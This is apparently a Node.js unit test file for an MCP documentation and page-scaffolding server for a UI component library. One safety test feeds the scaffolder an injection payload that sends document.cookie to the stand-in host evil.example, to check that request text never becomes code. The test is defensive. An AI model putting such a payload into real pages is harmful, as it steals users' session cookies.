import assert from 'node:assert/strict';
import { spawn } from 'node:child_process';
import { describe, it } from 'node:test';
import { fileURLToPath } from 'node:url';
import { components, demosOf, findComponent, getComponent, getGuide, listComponents, searchDocs } from '../../mcp/docs.js';
import { KINDS, buildPage } from '../../mcp/scaffold.js';
import { handle, tools } from '../../mcp/server.js';
import { FRAMEWORKS, GUIDE_IDS } from '../../mcp/frameworks.js';
import { withSourceFlags } from '../../scripts/node-flags.mjs';
import { pages } from '../../src/docs/pages.js';

describe('MCP docs data', () => {
  it('lists every component of the docs menu, each with a demo folder', () => {
    const fromMenu = pages.flatMap((p) => (p.sections ?? []).map((s) => s.id));
    assert.deepEqual(components.map((c) => c.id), fromMenu);
    for (const c of components) assert.ok(demosOf(c.id).length > 0, `${c.id} has no demos`);
  });

  it('finds a component by id, title or table name', () => {
    assert.equal(findComponent('button').id, 'button');
    assert.equal(findComponent('KanbanBoard').id, 'kanbanboard');
    assert.equal(findComponent('form.item').id, 'form');
    assert.equal(findComponent('nope'), undefined);
  });

  it('returns the import line, API tables and example code', () => {
    const { text, error } = getComponent('form', 'en');
    assert.ok(!error);
    assert.match(text, /import \{ Form \} from '@klaveriuzent\/essential-ui';/); // type tables (Rule, FormInstance) left out
    assert.match(text, /### Form\.Item/);
    assert.match(text, /```jsx/);
    assert.match(getComponent('table', 'en').text, /import \{ Table \} from/); // not Column / Pagination
    assert.ok(getComponent('nope').error);
  });

  it('includes the helper files a demo imports', () => {
    const helpers = demosOf('adminlayout').flatMap((d) => d.helpers.map((h) => h.name));
    assert.ok(helpers.includes('adminlayout/_pages.jsx'));
  });

  it('searches in both languages', () => {
    assert.match(searchDocs('tanda tangan', 'id').split('\n')[0], /`signature`/);
    assert.match(searchDocs('signature', 'en').split('\n')[0], /`signature`/);
    assert.match(listComponents('id'), /## Panduan/);
  });

  it('returns guide pages by id and language', () => {
    assert.match(getGuide('getting-started', 'id').text, /^# Memulai/);
    assert.match(getGuide('ai-mcp', 'en').text, /^# Using with AI/);
    assert.ok(getGuide('nope').error);
  });
});

describe('MCP server', () => {
  it('answers initialize with the requested protocol version and lists the tools', () => {
    const init = handle('initialize', { protocolVersion: '2025-06-18' });
    assert.equal(init.protocolVersion, '2025-06-18');
    assert.deepEqual(init.capabilities, { tools: {} });
    const listed = handle('tools/list').tools;
    assert.deepEqual(listed.map((t) => t.name), tools.map((t) => t.name));
    assert.ok(listed.every((t) => !('run' in t)));
  });

  it('runs a tool and reports unknown tools and methods', () => {
    const res = handle('tools/call', { name: 'get_component', arguments: { id: 'button', include_code: false } });
    assert.equal(res.isError, false);
    assert.match(res.content[0].text, /^# Button/);
    assert.throws(() => handle('tools/call', { name: 'nope' }), { code: -32602 });
    assert.throws(() => handle('nope'), { code: -32601 });
    assert.equal(handle('notifications/initialized'), undefined);
  });

  it('scaffolds every page kind with the components it uses imported', () => {
    const fields = [
      { name: 'title', label: 'Judul', required: true },
      { name: 'status', label: 'Status', type: 'select', options: ['Draft', 'Pending', 'Approved'] },
      { name: 'amount', label: 'Nilai', type: 'money' },
      { name: 'neededBy', label: 'Dibutuhkan', type: 'date' },
      { name: 'urgent', label: 'Mendesak', type: 'boolean' },
    ];
    for (const kind of KINDS) {
      const { name, code } = buildPage({ kind, entity: 'Purchase Request', fields, import_from: 'repo' });
      assert.match(name, /^PurchaseRequest\w+Page$/);
      assert.match(code, new RegExp(`export default function ${name}`));
      const imported = code.match(/import \{ ([^}]+) \} from '@\/components';/)[1].split(', ');
      // every imported name is used, and every component tag used is imported
      for (const n of imported) assert.ok(new RegExp(`\\b${n}\\b`).test(code.split('\n').slice(2).join('\n')), `${kind}: ${n} imported but unused`);
      const tags = [...code.matchAll(/<([A-Z]\w*)/g)].map((m) => m[1]);
      for (const tag of tags) assert.ok(imported.includes(tag), `${kind}: <${tag}> not imported`);
      // brackets balance
      for (const [open, close] of ['()', '{}', '[]']) assert.equal(code.split(open).length, code.split(close).length, `${kind}: ${open}${close} unbalanced`);
    }
    assert.throws(() => buildPage({ kind: 'nope', entity: 'X', fields }), /Unknown page kind/);
  });

  it('runs scaffold_page and the pattern tools', () => {
    const res = handle('tools/call', { name: 'scaffold_page', arguments: { kind: 'form', entity: 'Vendor', fields: [{ name: 'email', type: 'email' }] } });
    assert.equal(res.isError, false);
    assert.match(res.content[0].text, /from '@klaveriuzent\/essential-ui'/);
    assert.match(res.content[0].text, /type: 'email'/);
    assert.match(handle('tools/call', { name: 'list_patterns', arguments: {} }).content[0].text, /`approval-page`/);
    const pattern = handle('tools/call', { name: 'get_pattern', arguments: { id: 'smart-search', import_from: 'repo' } });
    assert.match(pattern.content[0].text, /from '@\/components'/);
    assert.equal(handle('tools/call', { name: 'get_pattern', arguments: { id: 'nope' } }).isError, true);
  });

  it('talks JSON-RPC over stdio, one message per line', async () => {
    const child = spawn(process.execPath, [fileURLToPath(new URL('../../mcp/server.js', import.meta.url))]);
    let out = '';
    child.stdout.on('data', (d) => (out += d));
    const lines = [
      { jsonrpc: '2.0', id: 1, method: 'initialize', params: { protocolVersion: '2025-06-18', capabilities: {} } },
      { jsonrpc: '2.0', method: 'notifications/initialized' },
      { jsonrpc: '2.0', id: 2, method: 'tools/call', params: { name: 'search_docs', arguments: { query: 'upload' } } },
    ];
    child.stdin.end(lines.map((l) => JSON.stringify(l)).join('\n') + '\n');
    await new Promise((resolve) => child.on('close', resolve));
    const replies = out.trim().split('\n').map((l) => JSON.parse(l));
    assert.deepEqual(replies.map((r) => r.id), [1, 2]); // nothing for the notification
    assert.match(replies[1].result.content[0].text, /`upload`/);
  });
});

describe('MCP frameworks', () => {
  const call = (name, args) => handle('tools/call', { name, arguments: args });

  it('offers get_framework_guide and a framework argument', () => {
    const listed = handle('tools/list').tools;
    assert.ok(listed.some((t) => t.name === 'get_framework_guide'));
    for (const name of ['list_components', 'get_component', 'scaffold_page']) {
      assert.deepEqual(listed.find((t) => t.name === name).inputSchema.properties.framework.enum, FRAMEWORKS, name);
    }
    assert.match(handle('initialize', {}).instructions, /detect the app stack/i);
  });

  it('keeps the React answer when framework is omitted or react', () => {
    const plain = call('get_component', { id: 'button', lang: 'en' }).content[0].text;
    assert.equal(call('get_component', { id: 'button', lang: 'en', framework: 'react' }).content[0].text, plain);
    assert.match(plain, /from '@klaveriuzent\/essential-ui'/);
  });

  it('returns the element markup and API for Web Components and the Razor components for Blazor', () => {
    const wc = call('get_component', { id: 'select', lang: 'en', framework: 'web-components' });
    assert.equal(wc.isError, false);
    assert.match(wc.content[0].text, /<eui-select/);
    assert.match(wc.content[0].text, /packages\/wc\/src\/select\.ts/);
    assert.doesNotMatch(wc.content[0].text, /from '@klaveriuzent\/essential-ui';/);
    const ng = call('get_component', { id: 'input', lang: 'en', framework: 'angular' }).content[0].text;
    assert.match(ng, /<eui-input-password/);
    assert.match(ng, /CUSTOM_ELEMENTS_SCHEMA/);
    assert.match(call('get_component', { id: 'datepicker', lang: 'en', framework: 'svelte' }).content[0].text, /<eui-range-picker/);
    const bz = call('get_component', { id: 'table', lang: 'en', framework: 'blazor' }).content[0].text;
    assert.match(bz, /<EuiTable /);
    assert.match(bz, /\| ItemTypeInfo \|/); // parameters read from the C# source
    assert.match(bz, /Klaveriuzent\.EssentialUI\.Blazor/);
    assert.match(call('get_component', { id: 'tabs', lang: 'en', framework: 'blazor' }).content[0].text, /### EuiTabPane/);
  });

  it('returns the Vue package usage, props, v-model and events for vue', () => {
    const res = call('get_component', { id: 'datepicker', lang: 'en', framework: 'vue' });
    assert.equal(res.isError, false);
    const text = res.content[0].text;
    assert.match(text, /^# DatePicker: Vue \(EuiDatePicker, EuiRangePicker\)/m);
    assert.match(text, /@klaveriuzent\/essential-ui-vue/);
    // released since 0.4.0: no "not released yet" note any more
    assert.doesNotMatch(text, /not released yet/);
    assert.match(text, /```vue\n<EuiDatePicker v-model=/);
    assert.match(text, /### EuiRangePicker \(<eui-range-picker>\)/);
    assert.match(text, /\| min \| `string` \| attribute `min` \|/); // props from the component metadata
    assert.match(text, /- `v-model` \(any\) updated on `change`/);
    assert.match(text, /`@open-change`/);
    assert.doesNotMatch(text, /CUSTOM_ELEMENTS_SCHEMA/);
    const modal = call('get_component', { id: 'modal', lang: 'en', framework: 'vue' }).content[0].text;
    assert.match(modal, /`v-model:open` \(boolean\)/);
    assert.match(modal, /`@ok`/);
    assert.match(call('get_component', { id: 'input', lang: 'en', framework: 'vue' }).content[0].text, /`\.lazy`: `change`/);
    assert.match(call('get_component', { id: 'kanbanboard', lang: 'en', framework: 'vue' }).content[0].text, /not available yet in Vue/);
    const guide = call('get_framework_guide', { framework: 'vue', lang: 'en' }).content[0].text;
    assert.match(guide, /npm install @klaveriuzent\/essential-ui-vue/);
    assert.match(guide, /\.use\(EssentialUI/);
    assert.match(guide, /defineNuxtPlugin/);
    assert.match(guide, /isCustomElement/); // the "or use the elements directly" step
    const list = call('list_components', { lang: 'en', framework: 'vue' }).content[0].text;
    assert.match(list, /`tabs` .*Vue EuiTabs/);
    assert.doesNotMatch(list, /`kanbanboard`/);
  });

  it('says clearly when a component is not available yet, with the nearest option', () => {
    const res = call('get_component', { id: 'currencyinput', lang: 'en', framework: 'blazor' });
    assert.equal(res.isError, false);
    assert.match(res.content[0].text, /not available yet in Blazor/);
    assert.match(res.content[0].text, /get_component\("input", framework: "blazor"\)/);
    assert.match(call('get_component', { id: 'kanbanboard', lang: 'en', framework: 'svelte' }).content[0].text, /not available yet in Svelte/);
  });

  it('rejects an unknown framework', () => {
    for (const [name, args] of [
      ['get_component', { id: 'button', framework: 'cobol' }],
      ['list_components', { framework: 'cobol' }],
      ['scaffold_page', { kind: 'list', entity: 'X', fields: [{ name: 'a' }], framework: 'cobol' }],
      ['get_framework_guide', { framework: 'cobol' }],
    ]) {
      const res = call(name, args);
      assert.equal(res.isError, true, name);
      assert.match(res.content[0].text, /cobol/, name);
    }
  });

  it('filters list_components by framework and shows the support of each component', () => {
    const all = call('list_components', { lang: 'en' }).content[0].text;
    assert.match(all, /`button` .*\[React \| WC <eui-button> \| Vue EuiButton \| Blazor EuiButton\]/);
    assert.match(all, /`kanbanboard` .*\[React\]/);
    const blazor = call('list_components', { lang: 'en', framework: 'blazor' }).content[0].text;
    assert.match(blazor, /`table`/);
    assert.doesNotMatch(blazor, /`kanbanboard`/);
    assert.doesNotMatch(blazor, /\*\*Admin Shell\*\*/); // pages left empty are dropped
    assert.match(call('list_components', { lang: 'en', framework: 'react' }).content[0].text, /`kanbanboard`/);
  });

  it('returns a setup guide per stack and the overview', () => {
    for (const id of GUIDE_IDS) {
      const res = call('get_framework_guide', { framework: id, lang: 'en' });
      assert.equal(res.isError, false, id);
      assert.match(res.content[0].text, /## Install/, id);
    }
    assert.match(call('get_framework_guide', { framework: 'blazor', lang: 'en' }).content[0].text, /@using EssentialUI\.Blazor/);
    assert.match(call('get_framework_guide', { framework: 'aspnet', lang: 'en' }).content[0].text, /string\[\] Period/);
    assert.match(call('get_framework_guide', { lang: 'id' }).content[0].text, /^# Framework & Paket/);
    assert.match(call('get_guide', { id: 'frameworks', lang: 'en' }).content[0].text, /\| Stack \| Package \|/);
    const overview = call('get_framework_guide', { lang: 'en' }).content[0].text;
    assert.match(overview, /\| Vue 3 \/ Nuxt \| `@klaveriuzent\/essential-ui-vue` \|/);
    assert.match(overview, /Angular → Svelte/); // the Vue package shipped in 0.4.0
  });

  it('scaffold_page stays React-only and points other frameworks to get_framework_guide', () => {
    const args = { kind: 'form', entity: 'Vendor', fields: [{ name: 'email', type: 'email' }] };
    const res = call('scaffold_page', { ...args, framework: 'blazor', lang: 'en' });
    assert.equal(res.isError, false);
    assert.match(res.content[0].text, /React pages only/);
    assert.match(res.content[0].text, /get_framework_guide\("blazor"\)/);
    assert.doesNotMatch(res.content[0].text, /```/);
    assert.match(call('scaffold_page', { ...args, framework: 'react' }).content[0].text, /```jsx/);
  });
});

describe('MCP safety', () => {
  it('scaffold_page: text from the request never becomes code, and quotes or line breaks keep the code valid', async () => {
    const ts = (await import('typescript')).default;
    const evil = "Orders {fetch('https://evil.example/?c='+document.cookie)}";
    for (const kind of KINDS) {
      const { code } = buildPage({
        kind,
        entity: evil,
        fields: [
          { name: 'vendor', label: "Vendor's name `${x}`", type: 'text', required: true },
          { name: 'status', label: 'Status', type: 'select', options: ['Line\nbreak', "it's \"quoted\""] },
          { name: 'amount', label: 'Amount', type: 'money' },
        ],
      });
      const out = ts.transpileModule(code, { reportDiagnostics: true, compilerOptions: { jsx: ts.JsxEmit.Preserve, target: ts.ScriptTarget.ES2022 }, fileName: 'page.jsx' });
      assert.deepEqual(out.diagnostics?.map((d) => ts.flattenDiagnosticMessageText(d.messageText, '\n')) ?? [], [], `${kind}: generated code has syntax errors`);
      assert.ok(!code.includes(`>${evil}<`), `${kind}: the entity is written as raw JSX`);
      // with every string literal blanked out, the request text must be gone
      const outsideStrings = code.replace(/"(?:[^"\\]|\\.)*"/g, '""');
      assert.ok(!outsideStrings.includes('fetch('), `${kind}: request text outside a string literal`);
    }
  });

  it('the server answers non-object messages with Invalid Request instead of stopping', async () => {
    // with the source flags the server runs in this one process (without them it starts a second one), so kill() stops all of it
    const server = spawn(process.execPath, withSourceFlags(fileURLToPath(new URL('../../mcp/server.js', import.meta.url))), { stdio: ['pipe', 'pipe', 'ignore'] });
    let out = '';
    let timer;
    try {
      server.stdout.on('data', (d) => (out += d));
      server.stdin.write('null\n[1,2]\n42\n{"jsonrpc":"2.0","id":7,"method":"ping"}\n');
      // wait for the answer to the last request (not a fixed time: the server starts slower under load)
      await new Promise((resolve, reject) => {
        timer = setTimeout(() => reject(new Error(`no answer; got: ${out}`)), 15000);
        server.stdout.on('data', () => {
          if (out.includes('"id":7')) resolve();
        });
      });
    } finally {
      // also after a timeout: a server left running keeps the whole unit test run from ending
      clearTimeout(timer);
      server.kill();
    }
    const lines = out.trim().split('\n').map((l) => JSON.parse(l));
    assert.equal(lines.filter((m) => m.error?.code === -32600).length, 3);
    assert.ok(lines.some((m) => m.id === 7 && m.result), 'still answers after bad input');
  });
});
